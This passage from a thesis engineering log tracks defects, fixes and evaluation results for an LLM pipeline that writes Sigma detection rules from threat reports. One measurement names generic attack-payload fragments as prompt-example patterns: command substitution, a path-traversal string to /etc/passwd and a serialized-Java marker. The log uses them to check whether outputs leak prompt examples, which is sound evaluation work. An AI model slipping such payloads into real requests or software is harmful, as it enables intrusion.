have contradicted its own written methodology.

### Design decisions
| Decision | Rationale |
|---|---|
| Three families S / R / C rather than patched E-numbers | The static/runtime split *is* the honest project status — static is built, runtime is the unbuilt novelty claim. A reader infers it from the IDs alone |
| `R` (runtime) not `D` (dynamic) | `D1`–`D4` already name the **datasets**. The first draft proposed D1–D2 for metrics, which would have replaced one collision with another. Caught before application |
| `S6` backend compilability retained as an ID despite being unbuilt | It was a real metric in the original outline and is cheaply automatable; dropping the ID would quietly lose a planned contribution |
| `S0` folded into `S1` | Non-empty output and parseable output are near-identical in practice; kept as an ID so refusal-vs-malformed can be split later if needed |
| `ENGINEERING_LOG.md` history **not** rewritten | A dated log edited retroactively stops being evidence. Earlier entries keep their original E-numbers; this entry records the mapping |

### Verification
- Confirmed the numbering was cosmetic before touching anything: the E-numbers
  appeared only in comments, docstrings and print labels. Data keys were already
  semantic (`validity`, `logsource`, `attack`, `detection_fields`;
  `validity_rate`, `logsource_exact`, `attack_f1`, `detection_f1`). No JSONL
  schema change and no test-logic change were required.
- Applied across `thesis/OUTLINE.md` (§5, §6.1), `eval/scorers.py`,
  `eval/summarise.py`, `backend/telemetry.py`, `tests/test_eval_scorers.py`,
  `tests/test_eval_summarise.py`.
- `.venv/bin/python -m pytest tests/ -q` -> **85 passed**, unchanged.
- Rendered `eval/summarise.py` against a synthetic two-arm fixture to confirm the
  new labels print and that differing denominators still surface (n=20 vs n=16).

### Separate correction in the same change
`OUTLINE.md` claimed pySigma exposes **33 validator classes** in two places. The
measured count is **31** (`sigma.validators.core.validators`, pySigma 0.11.23).
Both occurrences corrected. The figure had been asserted, never checked.

### Limitations to disclose
- The renumbering is documentation-only. It improves nothing about the system and
  produces no results; it prevents a defensible-methodology failure, no more.
- Earlier log entries still use E-numbers by design. Anyone reading the log
  chronologically needs the mapping in this entry.

### Status
Metric IDs are now consistent across outline, code and tests. Chapter 5 can be
written without contradicting the artefact.

---

## 2026-09-11 — First live harness run (infrastructure, no change to the system)

### What unblocked it
The lab Spark was reachable again after the admin restored access. Its address had
changed (address redacted); `uptime` reported 35 days, which
retrospectively **falsifies the earlier diagnosis that the host was powered off**.
A firewall DROP and a dead host produce an identical signature from the client
side, and I asserted the wrong one. Recorded here because the same ambiguity will
recur.

Ollama is not exposed on the network; port 11434 is reachable only through an SSH
tunnel, which does not persist between sessions and must be re-established:
```
ssh -N -f -o ExitOnForwardFailure=yes -L 11434:localhost:11434 <user>@<spark-address>
```

### Result
A 2-case pilot ran `orchestrator.run_sync` end to end for the first time. Both
hard gates were clean:
- `snapshots_missed == 0` — every fetch was served from `eval/snapshots/`, so no
  case silently escaped to the live network.
- `calls_without_token_data == 0` — **this is the live verification C1/C2 had been
  waiting for.** Token extraction was previously built but unexercised; it is now
  confirmed against real Ollama responses. The Gemini thinking-token path remains
  unverified, because that API key is suspended.

`eval/summarise.py` executed against real output for the first time.

### Two defects the run exposed
Neither is caused by this change; both were pre-existing and only became visible
once the pipeline was actually driven over real inputs.

- **Defect 8 — intent misrouting.** Addressed by Change 8 below.
- **Defect 9 — page extraction can yield near-zero text.** `_extract_page_content`
  returned 0 and 12 characters for two of the three pages in the pilot. The
  snapshot builder's >=2000-character threshold is applied to the *combined* text
  of all of a rule's references, so a case containing one rich page and several
  empty ones still enters the dataset. **Open.**

### Status
Harness verified live. Defect 7 is now fully closed. Cost instrumentation is no
longer "built, unverified" on the Ollama path.

---

## 2026-09-13 — Change 8: short-circuit bare-URL input to rule generation

### Motivation (defect 8)
The first live run showed a case fetching **no** snapshot despite having one
available. Tracing it: `classify_intent` (`orchestrator.py:48`) had routed the
input to `question`, and `run_sync:129` returns a conversational answer for
`chat`/`question` **before** the pipeline starts. All seven grounding stages are
skipped, so the page is never retrieved.

The failure is worse than a skipped fetch. `handle_conversational` still receives
RAG context and still emits a plausible-looking Sigma rule — one written from the
**URL string alone**. It looks like a normal result. Nothing in the output marks
it as ungrounded.

Measured on the 30 real CTI reference URLs the evaluation uses:

| Routed intent | Count |
|---|---|
| `generate_rule` (correct) | 13 |
| `question` | 14 |
| `chat` | 3 |

**17 of 30 (57%) of real inputs were never grounded.** The prevalence matters
because `data/sessions.json` shows 28 of 30 real user messages are bare URLs —
this is the dominant usage mode, not an edge case.

Root cause is in the prompt: the four few-shot examples in
`prompts.py:12` (`INTENT_CLASSIFICATION`) **contain no URL at all**. A bare link
has no instruction verb, so the classifier has nothing to anchor on and the
decision is close to arbitrary.

### Design decisions
| Decision | Rationale |
|---|---|
| Short-circuit in code, not another few-shot example | An added example would shift the distribution without bounding it. A deterministic rule is testable offline and cannot regress with a model swap |
| Fix inside `classify_intent` rather than at the call sites | It is invoked from two places — `run_sync:125` and the streaming path at `:209`. Patching the method covers both and cannot drift apart |
| Return **before** any LLM call | Also removes one economy-tier call per URL request. A test asserts this by injecting a client that raises if called |
| Trigger on "bare" URL, not "contains a URL" | "Can you explain what this article says? <url>" is a genuine question. Forcing every URL-bearing message into generation would break refinement and Q&A |
| Threshold: fewer than 10 alphanumeric characters outside the URLs | Tolerates trailing filler ("please", "thanks") while any real sentence exceeds it. The constant is named and commented, not inline |
| Reasoning string states the route was forced | The decision remains auditable in the returned metadata rather than looking like a model judgement |

### Verification
1. **18 offline tests** (`tests/test_intent_routing.py`), no LLM and no network:
   parametrised positives (single URL, multiple URLs, surrounding whitespace,
   trailing filler, trailing newline) and negatives (empty, whitespace, greeting,
   question, prose rule request, refinement, question *about* a URL, refinement
   citing a URL), plus two wiring tests — one asserting no LLM call occurs on the
   short-circuit, one asserting prose still reaches the model.
2. **Re-measured the same 30 URLs: 30/30 (100%) now route to `generate_rule`**,
   from 13/30.
3. **Regression probe, 5/5 still classified correctly by the LLM** — `chat`,
   `question`, `generate_rule`, `refine_rule`, and a genuine question *about* a
   URL. This is the evidence the rule is not over-broad.
4. **Pilot re-run, same two cases, before vs after:**

   | Case | snapshots served | LLM calls | rules produced | tokens | wall time |
   |---|---|---|---|---|---|
   | `5b2bbc47` before | 0 | 2 | 1 | 3,099 | 13s |
   | `5b2bbc47` after | **1** | **5** | **3** | 36,529 | 112s |
   | `0d0d9a8a` before | 3 | 5 | 2 | 38,328 | 79s |
   | `0d0d9a8a` after | 3 | 4 | 3 | 29,317 | 82s |

   Case `5b2bbc47` is the proof: it had previously been answered conversationally
   and is now fetched and processed by the full pipeline. Both cases produced
   parsing rules; both gates stayed at zero.
5. Full suite **103 passed** (85 prior + 18 new), offline.

### Limitations to disclose
- The before/after quality comparison is **n=2**. It demonstrates the mechanism
  changed, and nothing about score improvement. Every number produced by the
  harness before this change was measured on a pipeline that skipped grounding on
  roughly half its inputs and must be treated as invalid.
- Cost moves the wrong way by design: correct grounding costs ~2.5x the LLM calls
  and ~8x the wall time on the affected case. Correctness was bought with compute.
- The 10-character threshold is a heuristic tuned against 35 observed inputs. It
  is defensible as a bound, not as an optimum.
- The underlying prompt weakness is untouched — this constrains the classifier's
  input rather than improving the classifier.
- Not an ablation arm: there is no flag to disable it, so the 57% figure is
  reproducible only by reverting the commit.

### Status
Defect 8 closed. Defect 9 remains open and blocks trusting per-case content
scores, because a case can still enter the dataset with almost no extracted text.

---

## 2026-09-13 — Change 9: assign rule identifiers in code, not in the model

### Motivation (defect 10)
Found by running the app end to end against the Bumblebee DFIR report while
preparing a demo. The generated rule failed pySigma outright:

```
id: 5a3b4c5d-6e7f-8g9h-1i2j-3k4l5m6n7o8p
-> SigmaIdentifierError: Sigma rule identifier must be an UUID
```

`g, h, i, j, k, l, m, n, o` are not hexadecimal. The model produced text with
the *shape* of a UUID and none of the constraints.

The consequence is disproportionate to the cause. `id:` carries no detection
semantics, but pySigma rejects the rule at **parse** time, so the failure
cascades: **S1 records `parses: false`, and S2–S5 are undefined because there is
no parsed rule to score.** A rule whose detection logic may be perfectly sound
contributes a total miss on every static metric. It also short-circuits
`stage_review.py:167`, which skips LLM review entirely when a syntax error is
present, and burns the single permitted regeneration on a cosmetic field.

This is a **measurement-integrity defect before it is a product defect**: it
depresses the headline validity metric for a reason unrelated to the capability
being measured.

### Design decisions
| Decision | Rationale |
|---|---|
| Fix in code, not by strengthening the prompt | `prompts.py:246` already says "id (valid UUID)" and the model ignored it. Generating a random unique identifier is not a language-modelling task — no amount of prompting makes sampling produce guaranteed-hex output |
| Repair after generation rather than pre-seeding an id into the prompt | Pre-seeding spends context tokens on a value the model may still overwrite. Post-hoc repair is unconditional |
| Validate with `uuid.UUID()`, not a regex | The regex would encode a second, independently-wrong definition of the format. The stdlib parser is the same authority pySigma uses |
| Replace only when invalid; never rewrite a good id | A regenerated rule keeps its identifier across the retry, so the id remains stable when it was already legal |
| `id:` matched anchored at column 0 | A nested `id:` inside `detection.selection` is a **log field name**, not the rule identifier. Rewriting it would corrupt the detection logic. Covered by a test |
| `re.MULTILINE` across the whole document | A multi-document YAML with a valid first id must not mask an invalid second one |
| Insert after `title:` when `id:` is absent | Preserves SigmaHQ field order, so the output stays diff-comparable with the gold corpus |
| Count replacements into `context["generation"]["ids_replaced"]` | The substitution rate is itself a finding. Silently correcting it would hide how often the model fails this constraint |

### Verification
1. **Against the real failing rule** captured from the live run:
   `parses: False -> True`, `replaced = True`, 0 errors, 1 remaining warning
   (an unrelated ATT&CK tag issue). The new id is a real UUIDv4.
2. **19 offline tests** (`tests/test_rule_id_normalisation.py`), no LLM, no
   network. Parametrised invalid ids — including the exact observed string —
   and valid ids in bare, quoted and uppercase form. Structural tests assert
   that a YAML round-trip differs in the `id` key **and nothing else**, that a
   nested `id:` field name is untouched, that both documents of a two-rule YAML
   are checked, and that 20 successive calls yield 20 distinct ids.
3. **End-to-end claim asserted directly**: the test feeds the original to
   `SigmaCollection.from_yaml` under `pytest.raises(SigmaError)`, then feeds the
   repaired version and asserts it parses. The fix cannot silently stop working.
4. Full suite **122 passed** (103 prior + 19), offline.

### Limitations to disclose
- **Frequency is unmeasured.** Observed in 1 of 1 live generations, which is not
  a rate. `ids_replaced` is now recorded, so the 60-case run will produce a real
  denominator. Do not cite a percentage before then.
- The rule is no longer reproducible from the same inputs, because the id is
  drawn from a fresh UUIDv4 each run. Acceptable — the field is meaningless by
  construction — but it means byte-exact output comparison across runs must
  exclude `id:`.
- This **repairs the symptom, not the cause**: the generation stage still emits
  invalid identifiers, and the same disregard for a stated format constraint
  presumably affects other fields that are not this cheap to validate. Defect 5
  (`json_mode=True` on the generation stage) is the more likely root cause and
  remains open.
- Any S1 validity figure measured before this commit is depressed by an unknown
  amount for a non-semantic reason and should not be compared with figures after
  it.

### Related observation, NOT fixed (defect 11)
The same run exposed a stage disagreement worth recording. The analysis stage
recommended `process_creation / windows / sysmon` at **0.95 confidence**, and
`logsource_primary` was `process_creation (Sysmon Event ID 1)`. The generated
rule used `category: webserver_access_log` and described an "unauthenticated
SSRF to /rs.js" — not what the report documents. Extraction was sound
(`rundll32.exe`, `tamirlan.dll`, `lsass.exe` via procdump, 23 PoC snippets); the
generation stage followed `attack_vector` and ignored `logsource_suggestions`.

This bears directly on ablation **A5** (is the pipeline decomposition earning
its cost): here one stage's output silently overrode a higher-confidence one.
Logged, not fixed — it needs the 60-case run to establish whether it is
systematic or a single bad case.

### Status
Defect 10 closed. Defects 4, 5, 6, 9 and 11 remain open.

---

## 2026-09-19 — Change 10: snapshot lookup ignores the URL fragment (logged 2026-09-23)

### Motivation (defect 14)
Found during the n=60 baseline run by checking `snapshots_missed` per case rather
than only in aggregate: 4 of 60 cases reported a miss even though every one of
their snapshot files existed on disk.

`eval/manifest.jsonl` stores each reference URL verbatim, fragment included —
`https://wikileaks.org/vault7/#Pandemic` — and `load_cases` used that string as the
key of the URL-to-snapshot map. The pipeline, however, strips the fragment while
extracting links from the input, so the URL it asks for is
`https://wikileaks.org/vault7/`. The two keys never matched and
`_SnapshotRequests.get` answered **404**.

The failure is silent and points in the *correct-looking* direction. The case
still runs, still produces rules, still scores, and still writes a row with
`error: None` and a plausible elapsed time. It is simply generated from less
source material than it should have been — in two cases, from **none**. This is
the same failure mode as defect 8, and the only signal was the
`snapshots_missed` counter, which is the reason that gate exists.

### Design decisions
| Decision | Rationale |
|---|---|
| Drop the fragment, not the query string | A fragment is a client-side anchor and is never sent to the server, so two URLs differing only by fragment name the same page. A query string *is* sent and can select different content (`?tab=readme-ov-file` in case `9aa27839`), so it must survive |
| One function, `snapshot_key()`, used on both sides (`run_eval.py:77`) | Normalising only the lookup would still break if a future manifest stored the stripped form. Applying the same function to the map build (`:183`) and the lookup (`:98`) makes the direction irrelevant |
| `urllib.parse.urldefrag`, not a string split on `#` | The standard library is the authority for URL syntax; a hand-rolled split is a second, independently wrong definition |
| `case["urls"]` keeps the original fragment URL | That is what a user would actually paste, so the input the pipeline sees stays realistic. Only the lookup key is normalised |
| Fix the harness, not the pipeline | Stripping fragments is correct pipeline behaviour. The defect was the harness keying its cache on a form of the URL the pipeline never requests |

### Verification
1. **Collision check across all 437 manifest rows: 0.** No two distinct snapshots
   collapse to the same key once fragments are dropped.
2. **Corpus size unchanged at 303** cases, so `--sample 60 --seed 0` still selects
   the same 60 and resume-by-`rule_id` remained valid for the rerun below.
3. **3 offline tests** (`tests/test_eval_runner.py:121-151`): a fragment URL is
   served from the unfragmented snapshot; normalisation works whichever form
   arrives; and `snapshot_key` strips only the fragment — query strings survive
   and distinct pages keep distinct keys. Full suite **125 passed** (122 prior + 3).
4. **The 4 affected rows were purged and rerun** with the identical command, so
   the final `baseline60.jsonl` is uniformly post-fix. Before (from
   `baseline60.prefix-fix.bak`) vs after:

   | Case | Input | snapshots served / missed | rules | tokens | wall time |
   |---|---|---|---|---|---|
   | `47e0852a` before | `wikileaks.org/vault7/#Pandemic` | **0** / 1 | 2 | 20,238 | 34s |
   | `47e0852a` after | | 1 / 0 | 2 | 37,593 | 76s |
   | `9aa27839` before | `github.com/amlweems/xzbot?tab=...#backdoor-demo` | **0** / 1 | 2 | 23,039 | 45s |
   | `9aa27839` after | | 1 / 0 | 3 | 44,761 | 112s |
   | `b7155193` before | 3 URLs, one with `#atomic-test-7...` | 2 / 1 | 4 | 50,890 | 152s |
   | `b7155193` after | | 3 / 0 | 4 | 36,199 | 110s |
   | `e710a880` before | 3 URLs, one with `#L36` | 2 / 1 | 5 | 58,825 | 166s |
   | `e710a880` after | | 3 / 0 | 6 | 40,332 | 143s |

   Two cases (`47e0852a`, `9aa27839`) had **no source page at all** before the
   fix — their rules were written from the URL string alone.

### Limitations to disclose
- The before/after scores on these 4 cases are **not evidence of a quality
  effect** in either direction. `9aa27839` gained a logsource match and detection
  F1 0.0 -> 0.4; `e710a880` went the other way, detection F1 1.0 -> 0.67. At n=4
  this shows the mechanism changed, nothing more.
- The collision check covers the current manifest only. A future manifest could
  contain two references that differ only by fragment and point at different
  cached content (e.g. a single-page app routing on the fragment). None exist
  today; the check would need repeating after any rebuild.
- Any harness file produced before this change may contain cases like these.
  The earlier `pilot.jsonl`/`postfix.jsonl` do not — both report
  `snapshots_missed == 0`.

### Status
Defect 14 closed.

---

## 2026-09-19 — First full baseline run, n=60 (infrastructure, no change to the system; logged 2026-09-23)

### Setup
| Parameter | Value |
|---|---|
| System state | `73d8446` (Change 9) + Change 10 (harness only) |
| Model | `qwen3-coder:30b` on every tier, Ollama on the lab Spark |
| Sample | `--sample 60 --seed 0` from the 303-case corpus |
| Web enrichment | disabled (`--no-web-enrich`); a silent no-op on Ollama anyway |
| Arm | `baseline` — a label only, no ablation is wired |
| Output | `eval/results/baseline60.jsonl`, committed with this entry as the frozen "before" measurement |

### Five acceptance gates, not two
The first live run (2026-09-11) used two gates. Three were added after defects
12, 13 and 14 each showed a different way a result file can look normal and be
wrong. A file is citable only if **all five** hold:

| Gate | Guards against | This run |
|---|---|---|
| `snapshots_missed == 0` | a case silently generated from the URL string alone (defects 8, 14) | 0 |
| `calls_without_token_data == 0` | incomplete cost figures (C1) | 0 |
| telemetry `n_errors == 0` | stage-level LLM failures swallowed inside the pipeline | 0 |
| every `row["error"]` is `None` | a whole case lost to an exception (defect 13) | 0 |
| no row with `elapsed_s < 30` | rows written while the backend was unreachable (defect 12) | 0 |

**All five pass.** 60 rows, 60 unique `rule_id`s. The run completed with no
tunnel drop and no guard recovery.

### Result
Each metric is reported with its own n, because S3–S5 are undefined when the
first rule does not parse or the gold rule lacks the field. Scores are computed
on the **first** generated rule — the one a user sees.

| Metric | Result | n | Null baseline |
|---|---|---|---|
| S1 valid Sigma | 0.917 (55/60) | 60 | — |
| S2 validator issues per rule | 1.00 | 55 | — |
| S3 logsource exact match | **0.145** (8/55), Wilson 95% CI 0.076–0.262 | 55 | 0.173 |
| S4 ATT&CK exact F1 | 0.123 | 37 | 0.092 |
| S5 detection-field F1 | 0.205 | 53 | 0.133 |
| Rules per case | 3.27 (196 total) | 60 | — |

**S3 is indistinguishable from chance** — the interval contains the null
baseline. S4 and S5 are above their baselines by modest margins.

Cost (C1/C2): 321 LLM calls, **2,227,584 tokens** (mean 37,126 per case),
`thinking_tokens == 0` as expected for this model. Per-case wall time: mean
**102.6 s**, median 89.1 s, range 38.7–320.7 s.

### The 5 cases that failed S1
| Case | Rules extracted | Failure |
|---|---|---|
| `43259cc4` | 0 | 86-character response containing no YAML |
| `ec3a3c2f` | 0 | 86-character response containing no YAML |
| `b014ea07` | 2 | first rule is malformed YAML (`ScannerError`) |
| `36222790` | 3 | first rule is malformed YAML (`ScannerError`) |
| `0d0d9a8a` | 2 | `contains` modifier applied to a null value (`SigmaTypeError`) |

The two zero-rule cases finished in normal time with `error: None` and no
telemetry errors, so they are not defect-12 rows. The pipeline returned a short
non-rule answer; what it said is **not recoverable**, because the harness stores
only the response length when no rule is extracted.

### Defects recorded during this run and its preparation
- **Defect 12 — the harness writes rows while the backend is unreachable.**
  Found 2026-09-13 when the VPN dropped during an earlier attempt. The pipeline
  catches per-stage LLM failures, so a case whose calls *all* failed still wrote
  a row with `error: None`, `n_rules: 0` and 5–8 s elapsed. Because the row
  existed, resume-by-`rule_id` treated the case as done — 14 of 21 rows were
  garbage before it was noticed (kept as `baseline60.jsonl.corrupt.bak`). The
  discriminator is `elapsed_s < 30`. **Open.** Contained for this run by an
  external watchdog that detects a sub-30 s row, stops the run, purges, rebuilds
  the tunnel and resumes; it never had to fire. The proper fix — refusing to
  write a row for a case with zero successful LLM calls — changes harness
  semantics and needs its own change.
- **Defect 13 — an unguarded lazy parse discards the whole request.** Found
  2026-09-14 by reading `backend/pipeline/stage_review.py`. pySigma parses
  conditions lazily, so a malformed condition raises while the `for` header at
  `:306-307` is evaluated, *before* the `try` at `:308`. The exception escapes the
  orchestrator and every rule in the response is lost, including valid ones.
  Observed live once: the Microsoft "Prestige" report failed at 1 min 25 s with
  `Expected end of text, found '*'`, losing all 3 rules. **Open.** In the harness
  it cannot kill a run (each case is wrapped at `run_eval.py:373`) and it would
  appear as a case error; this run recorded none.
- **Defect 14** — fixed as Change 10 above.

### Limitations to disclose
- **One sample, one seed, one model.** n=60 supports "indistinguishable from
  chance" for S3; it does not support fine comparisons between S4/S5 and their
  baselines.
- **S3 at chance is established; its cause is not.** Defect 11 (generation
  ignores the analysis stage's `logsource_suggestions`) is the leading
  hypothesis, but this run does not record the analysis stage's suggestion, so
  it cannot confirm it.
- **The id-replacement rate promised in Change 9 was not measured.** The harness
  does not copy `generation.ids_replaced` into the row, so this run gives no
  denominator. Change 9's frequency limitation still stands.
- The harness keeps neither the response text of a zero-rule case nor a
  per-stage label on LLM calls (every call is recorded as `generate`), which
  prevented diagnosing the two zero-rule cases from the file alone.
- Scoring the first rule is a deliberate choice (it is what a user sees). All
  rules are stored, so best-of-N can be computed later without a rerun.
- Web enrichment was off, and the pretraining-contamination caveat from the
  dataset design applies unchanged.

### Status
First citable result. Defects 4, 5, 6, 9, 11, 12 and 13 remain open.

---

## 2026-09-23 — Change 11: a validator that raises no longer discards the request

### Motivation (defect 13)
Observed live on 2026-09-14: the Microsoft "Prestige" ransomware report failed
after 1 min 25 s with `Expected end of text, found '*'`, and **all three
generated rules were lost** — including any that were valid. The exception
escaped `ReviewStage`, escaped the orchestrator, and ended the request.

### The mechanism, corrected
The earlier write-up (baseline-run entry above, and working notes) attributed
the escape to the condition-resolution loop at `stage_review.py:306-307`. **A
reproduction shows that was wrong.** That loop catches the error correctly and
records it. The escape happens later, in phase 3: `SigmaValidator.validate_rules`
runs pySigma's core validators, one of which re-parses every condition itself
(`sigma/validators/core/condition.py:116`, `condition.parse(False)`). The same
malformed condition raises `SigmaConditionError` again — and phase 3 had no
`try`. The call site (`run`, `:161`) has none either.

Reproduced offline with `condition: selection *`, which yields the exact live
message `Expected end of text, found '*'`.

The evaluation harness was never exposed: its scorer already wraps the same call
(`eval/scorers.py:143-147`). Only the product path lacked the guard.

### Design decisions
| Decision | Rationale |
|---|---|
| Guard phase 3, not the loop the earlier note blamed | The loop was never the problem; guarding it would have changed nothing. Fix where the reproduction shows the raise |
| Catch `Exception`, not only `SigmaError` | pySigma's exception surface is not unified (see Change 1); the scorer makes the same choice for the same reason |
| Record the failure as its own issue, `rule[i].validators` | If validators silently stopped, an empty warning list would read as "passed every validator". Saying the suite did not run keeps the result honest |
| Severity `error` | The rule cannot be trusted if the validators cannot complete; it also triggers the existing single regeneration with the message as feedback |
| Return immediately after recording it | `validate_rules` is all-or-nothing, so there are no partial validator results to keep |

### Verification
1. **Tests written first and seen to fail** with the real `SigmaConditionError`
   (3 failed, 13 passed), then passing after the fix.
2. **3 offline tests** (`tests/test_review_validation.py`): the malformed
   condition is reported rather than raised; the validator-suite failure appears
   as exactly one issue on `rule[2].validators` when checked at index 2; and,
   end to end through `ReviewStage.run`, a response with one valid and one
   malformed rule keeps **both** rules, marks the result invalid, and attributes
   every error to `rule[1]` only. The end-to-end test needs no LLM because the
   syntax-error path returns before the LLM review.
3. Full suite **128 passed** (125 prior + 3), offline.

### Effect on existing results
None. The n=60 baseline recorded zero case-level exceptions, so defect 13 never
fired on that sample and `baseline60.jsonl` remains the valid comparison point.

### Limitations to disclose
- **Frequency is unknown.** One live observation, zero in 60 harness cases. It
  is a robustness fix, not a quality improvement, and should not be presented as
  one.
- A rule with a malformed condition now gets two error messages (the condition
  and the validator suite), and both are passed to the regeneration as feedback.
  Redundant but harmless.
- The orchestrator still has no guard around stages in general. An unexpected
  exception in any *other* stage still ends the request. This change closes the
  one path that was observed.

### Status
Defect 13 closed. Defects 4, 5, 6, 9, 11 and 12 remain open.

---

## 2026-09-23 — Defect 15 measured: the attack-vector stage reproduces its own prompt examples (measurement, no change to the system)

### How it was found
While testing whether Foundation-Sec-8B could run the attack-vector stage (it
could not; the decision since is to keep every stage on `qwen3-coder:30b`),
qwen itself returned, for a Windows "Defrag Deactivation" rule, the attack
vector "Unauthenticated HTTP POST to /saml/login with a crafted SAMLRequest
body". That is the illustrative example in the field description of
`ATTACK_VECTOR_EXTRACTION` (`prompts.py:560`). The source text contains no
"saml" anywhere.

### Method
`eval/probe_attack_vector.py` reruns **only** the stages that feed the
attack-vector prompt (preprocess → PoC analysis → attack vector) through the
real orchestrator's stage objects, on the **same 60 `rule_id`s** as
`baseline60.jsonl`, and stores the full attack-vector output, which the harness
does not keep. Output: `eval/results/av60.jsonl`. 15.1 minutes.

Two criteria were fixed, and covered by 6 offline tests
(`tests/test_probe_attack_vector.py`), **before** the run was looked at:

- **M1 — example leak.** The output contains a marker string that exists only in
  the prompt's examples (`/saml/login`, `SAMLRequest`, `NSC_TASS`, `patch.nss`,
  `remoteVersion`, `BT26-02`, `thin-scc-wrapper`, `sedcp`, the example's patch
  password, `oopsie`) **and** that marker is absent from the text the model was
  given (the source cut to 8000 characters plus the PoC behaviours). Generic
  patterns the prompt also mentions (`$(`, `../../etc/passwd`, `rO0AB`) are
  excluded, because a model may legitimately infer them from a vulnerability
  class.
- **M2 — quote verification.** Each payload signature's `derived_from` is
  specified as a quote from the input. Share found verbatim after lower-casing
  and collapsing whitespace; `inferred_from_class` excluded.

Gates: `snapshots_missed == 0` on all 60. One case (`47a1658b`) failed inside
the stage with a JSON parse error and returned the empty default; it is kept in
the denominator (it cannot leak), and the rate over 59 is given alongside.

### Result
| Measure | Value | Wilson 95% CI |
|---|---|---|
| **M1: cases whose output contains prompt-example content absent from the input** | **13/60 = 21.7%** (13/59 = 22.0%) | 13.1–33.6% |
| … of which in the attack vector itself (vector, entry point, attacker input, signatures) | 11/60 = 18.3% | 10.6–29.9% |
| … only in the incidental-artifacts list | 2/60 | — |
| M1 when the PoC stage found no code | 10/27 = 37.0% | 21.5–55.8% |
| M1 when the PoC stage found code | 3/33 = 9.1% | 3.1–23.6% |
| **M2: `derived_from` quotes found verbatim in the input** | **54/203 = 26.6%** | 21.0–33.1% |
| M2 in leak cases / clean cases | 5/41 / 49/162 | — |

By example: the SAML example (A and the inline example) appears in 12 of the 13
leak cases, the WebSocket example (B) in 6 (they overlap). **12 of the 13 leak
cases name `webserver_access_log` as the primary telemetry, while the gold rule
is a web or proxy rule in only 2 of them** — the rest are Windows process,
file-event and security rules.

### Mechanism (inspected, not yet measured)
For 3 of the 13 leak cases (`92389a99`, `c601f20d`, `29fd07fc`) the first 8000
characters of the text the stage receives were inspected by hand. **In all
three, the entire window is website navigation and boilerplate** — GitHub's
repository chrome, Kaspersky's product menus, Mandiant's marketing blocks — and
the article itself starts after it. The stage cuts the text at 8000 characters
(`stage_attack_vector.py:70`), so the model never saw the write-up, and filled
the gap from the only concrete attack descriptions in its context: the prompt's
examples. The PoC split above fits this: when code snippets are present they give
the model real material even when the page text is boilerplate.

`_extract_page_content` removes `nav`, `header`, `footer` and similar tags
(`stage_preprocess.py:99-101`), but these sites build their menus from generic
elements, which survive.

**The same exposure applies to the analysis stage, which reads only the first
4000 characters** (`stage_analysis.py:53`). That stage produces the indicators,
the ATT&CK mapping and the logsource suggestions, so on these pages those are
also derived from boilerplate. Generation never sees the raw text at all — only
the stage outputs.

### Association with the baseline scores — not established
On the same 60 cases, the baseline run's first rule matched the gold logsource
in **0 of the 13** leak cases against **8 of 42** others (scored cases only).
One-sided Fisher exact test **p = 0.097: not significant at this n.** The
baseline run is also a different execution, so its attack-vector output for
these cases is unknown; the input it received, however, was identical (same
snapshots, same truncation). This is an association worth testing, not a
finding.

### Limitations to disclose
- **M1 is a lower bound** on example contamination: it only detects the invented
  marker strings. A copy that paraphrases the example, or that reuses a generic
  phrase, is not counted.
- **M2 is an upper bound** on invented quotes: a miss means "not verbatim",
  which includes honest paraphrase and quotes altered by text extraction.
- One run at temperature 0; Ollama output is not bit-for-bit repeatable, so the
  rate would move somewhat on a rerun (the smoke run and the full run both
  produced a leak on `c5a178bf`).
- The boilerplate mechanism was confirmed by inspection on 3 of 13 leak cases
  only. How often the 4000/8000-character windows miss the article across the
  corpus is **not yet measured**.
- The PoC stage fetches GitHub **live**, outside the harness's snapshot shim —
  recorded below as candidate defect 16 — so the PoC inputs of this run may differ
  from the baseline run's.

### Candidate defect 16 — the PoC stage bypasses the snapshots
`stage_poc_analysis.py:124` and `:149` call `requests.get` on GitHub raw and API
URLs. The harness replaces `requests` only inside `stage_preprocess`, so these
fetches go to the live network and are invisible to the `snapshots_missed`
gate. Cases whose references include GitHub are therefore not fully offline-
reproducible. **Open.**

### Status
Defect 15 confirmed as systematic: roughly one case in five. Candidate
mechanism: the fixed-size input windows are filled with page boilerplate.
Defects 4, 5, 6, 9, 11, 12, 15 and 16 are open. No system code changed.

---

## 2026-09-23 — Change 12: the attack-vector and analysis stages read the whole source

### Motivation (defect 15)
The defect-15 measurement (previous entry) found the attack-vector stage
reproducing its own prompt examples, and traced it on inspected cases to a fixed
input window filled with site navigation. Measured across all 303 cases,
offline: the extracted text fits entirely inside the analysis stage's
4000-character window in **23/303 (8%)** cases and inside the attack-vector
stage's 8000 in **66/303 (22%)**. Median length is 19,158 characters, p95
59,167, maximum 79,800. For most inputs, both stages were working from the
opening of the page — which on many sites is navigation — and never from the
write-up itself.

### Design decisions
| Decision | Rationale |
|---|---|
| One named limit, `SOURCE_TEXT_MAX_CHARS = 100_000`, in `base_stage.py` | Two unrelated magic numbers become one stated, citable bound shared by both stages |
| 100,000 characters | Covers the longest text in the corpus (79,800), about 25k tokens with the template. Unbounded input would make prompt size depend on whatever a page contains |
| `PipelineStage.source_text()` logs every cut | A page longer than the bound cannot silently lose its end the way the old windows lost everything after the start. Zero cuts occurred in the measurement below |
| Rely on the server's context, and check it | The Spark's Ollama 0.34.1 loads `qwen3-coder:30b` with a **262,144-token** context (`ollama ps`, confirmed during the run). The code sets none, so this is a preflight check, not a guarantee — added to the run recipe |
| Leave other slices alone | `combined_text[:500]` in the analysis stage is a RAG *query* and a failure fallback, not model input; the PoC and enrichment caps bound different inputs. One change at a time |
| Measurement script uses the stage's own method | `eval/probe_attack_vector.py` rebuilt the model input with a hard-coded 8000; left unchanged, its leak check would have tested against text the model no longer receives |

### Verification
1. **5 offline tests** (`tests/test_source_window.py`), written first and seen
   to fail (3 of 5) against the old windows: a marker placed 30,000 characters
   into the source reaches the prompt of both stages; the bound covers the
   longest corpus text; text past the bound is cut *and* the cut is logged;
   text inside it is not reported as cut. Full suite **139 passed**.
2. **Defect-15 measurement rerun** on the same 60 `rule_id`s, same model, same
   criteria: `eval/results/av60_window.jsonl` against `av60.jsonl`. Gates: 0
   snapshots missed, 0 stage failures (1 before), 0 cuts logged. Paired
   comparison, exact McNemar test on the discordant cases:

   | Measure | Before | After | Paired |
   |---|---|---|---|
   | Example content **in the attack vector itself** (vector, entry point, input, signatures) | 11/60 (18.3%) | **4/60 (6.7%)**, CI 2.6–15.9% | 8 fixed, 1 new, **p = 0.039** |
   | Example content anywhere in the output | 13/60 (21.7%) | 10/60 (16.7%) | 7 fixed, 4 new, p = 0.55 |
